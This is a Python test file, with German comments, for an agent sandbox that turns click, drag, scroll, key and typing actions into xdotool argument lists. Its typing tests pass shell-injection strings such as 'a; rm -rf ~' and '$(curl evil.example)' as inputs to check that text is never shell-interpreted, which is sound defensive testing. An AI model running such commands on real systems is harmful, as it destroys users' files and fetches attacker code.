"""`xdotool_commands` und `XDOTOOL_KEYS` (Spezifikation: docs/SPEC-SANDBOX.md, Abschnitt 4).

Reine Funktion: jede Aktion wird zu festen argv-Tupeln. Text vom Modell bleibt genau ein
argv-Element hinter `--` (keine Shell, keine Optionen aus Text).
"""

from __future__ import annotations

import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

from click_agent.domain.actions import (
    KNOWN_KEYS,
    Click,
    Drag,
    Key,
    MouseButton,
    Point,
    Scroll,
    TypeText,
)
from click_agent.sandbox.x11 import XDOTOOL_KEYS, xdotool_commands


def mousemove(x: int, y: int) -> tuple[str, ...]:
    return ("xdotool", "mousemove", str(x), str(y))


# --- Click -----------------------------------------------------------------------------------


@pytest.mark.parametrize(("button", "number"), [("left", "1"), ("middle", "2"), ("right", "3")])
def test_click_maps_button_to_xdotool_number(button: MouseButton, number: str) -> None:
    action = Click(point=Point(x=12, y=34), button=button)
    assert xdotool_commands(action) == (
        ("xdotool", "mousemove", "12", "34", "click", "--repeat", "1", number),
    )


@pytest.mark.parametrize("count", [1, 3])
def test_click_repeats_count_times(count: int) -> None:
    action = Click(point=Point(x=5, y=6), count=count)
    assert xdotool_commands(action) == (
        ("xdotool", "mousemove", "5", "6", "click", "--repeat", str(count), "1"),
    )


def test_click_coordinates_are_plain_decimal_strings_at_the_edges() -> None:
    assert xdotool_commands(Click(point=Point(x=0, y=0))) == (
        ("xdotool", "mousemove", "0", "0", "click", "--repeat", "1", "1"),
    )
    assert xdotool_commands(Click(point=Point(x=1279, y=799), button="right", count=2)) == (
        ("xdotool", "mousemove", "1279", "799", "click", "--repeat", "2", "3"),
    )


# --- Drag ------------------------------------------------------------------------------------


def test_drag_presses_left_button_moves_and_releases() -> None:
    action = Drag(start=Point(x=10, y=20), end=Point(x=300, y=400))
    assert xdotool_commands(action) == (
        (
            "xdotool",
            "mousemove",
            "10",
            "20",
            "mousedown",
            "1",
            "mousemove",
            "300",
            "400",
            "mouseup",
            "1",
        ),
    )


# --- Scroll ----------------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("dx", "dy", "button", "repeat"),
    [
        pytest.param(0, -3, "4", "3", id="hoch"),
        pytest.param(0, 2, "5", "2", id="runter"),
        pytest.param(-1, 0, "6", "1", id="links"),
        pytest.param(4, 0, "7", "4", id="rechts"),
    ],
)
def test_scroll_single_direction_moves_then_clicks_wheel_button(
    dx: int, dy: int, button: str, repeat: str
) -> None:
    action = Scroll(point=Point(x=50, y=60), dx=dx, dy=dy)
    assert xdotool_commands(action) == (
        mousemove(50, 60),
        ("xdotool", "click", "--repeat", repeat, button),
    )


@pytest.mark.parametrize(
    ("dx", "dy", "vertical", "horizontal"),
    [
        pytest.param(2, -1, ("1", "4"), ("2", "7"), id="hoch-rechts"),
        pytest.param(-3, 5, ("5", "5"), ("3", "6"), id="runter-links"),
    ],
)
def test_scroll_both_directions_emits_vertical_then_horizontal(
    dx: int, dy: int, vertical: tuple[str, str], horizontal: tuple[str, str]
) -> None:
    action = Scroll(point=Point(x=7, y=8), dx=dx, dy=dy)
    assert xdotool_commands(action) == (
        mousemove(7, 8),
        ("xdotool", "click", "--repeat", *vertical),
        ("xdotool", "click", "--repeat", *horizontal),
    )


@settings(max_examples=100, deadline=None)
@given(
    dx=st.integers(min_value=-50, max_value=50),
    dy=st.integers(min_value=-50, max_value=50),
)
def test_scroll_wheel_clicks_add_up_to_the_movement(dx: int, dy: int) -> None:
    if dx == 0 and dy == 0:
        return
    commands = xdotool_commands(Scroll(point=Point(x=1, y=2), dx=dx, dy=dy))
    assert commands[0] == mousemove(1, 2)
    clicks = {cmd[4]: int(cmd[3]) for cmd in commands[1:]}
    assert all(cmd[:3] == ("xdotool", "click", "--repeat") for cmd in commands[1:])
    expected: dict[str, int] = {}
    if dy < 0:
        expected["4"] = -dy
    if dy > 0:
        expected["5"] = dy
    if dx < 0:
        expected["6"] = -dx
    if dx > 0:
        expected["7"] = dx
    assert clicks == expected
    assert len(commands) == 1 + len(expected)


# --- TypeText --------------------------------------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        pytest.param("Hallo BDS421", id="normal"),
        pytest.param("-rf /", id="minus-anfang"),
        pytest.param("a; rm -rf ~", id="semikolon"),
        pytest.param("$(curl evil.example)", id="kommando-ersetzung"),
        pytest.param("`id` && echo $HOME | cat", id="backticks-und-pipes"),
        pytest.param("Grüße aus Köln, ß", id="umlaute"),
        pytest.param("Zeile 1\nZeile 2", id="zeilenumbruch"),
    ],
)
def test_type_text_is_one_argv_element_after_double_dash(text: str) -> None:
    assert xdotool_commands(TypeText(text=text)) == (
        ("xdotool", "type", "--delay", "20", "--", text),
    )


@settings(max_examples=200, deadline=None)
@given(text=st.text(min_size=1, max_size=80))
def test_any_text_stays_unchanged_as_last_argv_element(text: str) -> None:
    commands = xdotool_commands(TypeText(text=text))
    assert commands == (("xdotool", "type", "--delay", "20", "--", text),)


# --- Key -------------------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("keys", "chord"),
    [
        pytest.param(("enter",), "Return", id="einzeln-keysym"),
        pytest.param(("ctrl", "s"), "ctrl+s", id="ctrl-s"),
        pytest.param(("s", "ctrl"), "ctrl+s", id="modifier-hinten-angegeben"),
        pytest.param(("shift", "ctrl", "t"), "ctrl+shift+t", id="zwei-modifier"),
        pytest.param(
            ("super", "shift", "alt", "ctrl", "x"), "ctrl+alt+shift+super+x", id="alle-modifier"
        ),
        pytest.param(("alt", "f4"), "alt+F4", id="alt-f4"),
        pytest.param(("ctrl", "pageup"), "ctrl+Prior", id="modifier-mit-keysym"),
        pytest.param(("shift", "ctrl"), "ctrl+shift", id="nur-modifier"),
    ],
)
def test_key_puts_modifiers_first_in_fixed_order_and_maps_keysyms(
    keys: tuple[str, ...], chord: str
) -> None:
    assert xdotool_commands(Key(keys=keys)) == (("xdotool", "key", "--", chord),)


def test_key_non_modifiers_follow_in_order_of_keys() -> None:
    action = Key(keys=("b", "ctrl", "a"))
    # `Key` sortiert intern; die Nicht-Modifier folgen in der Reihenfolge von `action.keys`.
    rest = [XDOTOOL_KEYS[k] for k in action.keys if k != "ctrl"]
    assert xdotool_commands(action) == (("xdotool", "key", "--", "+".join(["ctrl", *rest])),)


def test_key_with_unknown_name_raises_value_error() -> None:
    with pytest.raises(ValueError):  # noqa: PT011  (Spezifikation nennt keine Meldung)
        xdotool_commands(Key(keys=("xyz",)))


# --- XDOTOOL_KEYS ----------------------------------------------------------------------------


def test_xdotool_keys_covers_every_known_key() -> None:
    assert set(XDOTOOL_KEYS) >= KNOWN_KEYS


def test_xdotool_keys_matches_spec_table() -> None:
    expected = {
        **{c: c for c in "abcdefghijklmnopqrstuvwxyz0123456789"},
        **{f"f{n}": f"F{n}" for n in range(1, 25)},
        "enter": "Return",
        "tab": "Tab",
        "space": "space",
        "backspace": "BackSpace",
        "delete": "Delete",
        "escape": "Escape",
        "insert": "Insert",
        "home": "Home",
        "end": "End",
        "pageup": "Prior",
        "pagedown": "Next",
        "up": "Up",
        "down": "Down",
        "left": "Left",
        "right": "Right",
        "ctrl": "ctrl",
        "alt": "alt",
        "shift": "shift",
        "super": "super",
        "capslock": "Caps_Lock",
        "printscreen": "Print",
        "menu": "Menu",
        "plus": "plus",
        "minus": "minus",
        "comma": "comma",
        "period": "period",
        "slash": "slash",
    }
    assert {k: XDOTOOL_KEYS[k] for k in expected} == expected


def test_every_known_key_alone_produces_one_key_command() -> None:
    for key in sorted(KNOWN_KEYS):
        assert xdotool_commands(Key(keys=(key,))) == (("xdotool", "key", "--", XDOTOOL_KEYS[key]),)


# --- Regression: kein `--sync` (Spezifikation 1.1, Abschnitt 4) ------------------------------

_points = st.builds(
    Point, x=st.integers(min_value=0, max_value=1279), y=st.integers(min_value=0, max_value=799)
)
_mouse_actions = st.one_of(
    st.builds(
        Click,
        point=_points,
        button=st.sampled_from(["left", "middle", "right"]),
        count=st.integers(min_value=1, max_value=3),
    ),
    st.builds(Drag, start=_points, end=_points),
    st.builds(
        Scroll,
        point=_points,
        dx=st.integers(min_value=-10, max_value=10),
        dy=st.integers(min_value=1, max_value=10),
    ),
)


@settings(max_examples=100, deadline=None)
@given(action=_mouse_actions)
def test_no_argv_contains_sync_option(action: Click | Drag | Scroll) -> None:
    """Live-Befund: Steht der Zeiger schon am Ziel, hängt `mousemove --sync` ewig."""
    for argv in xdotool_commands(action):
        assert "--sync" not in argv
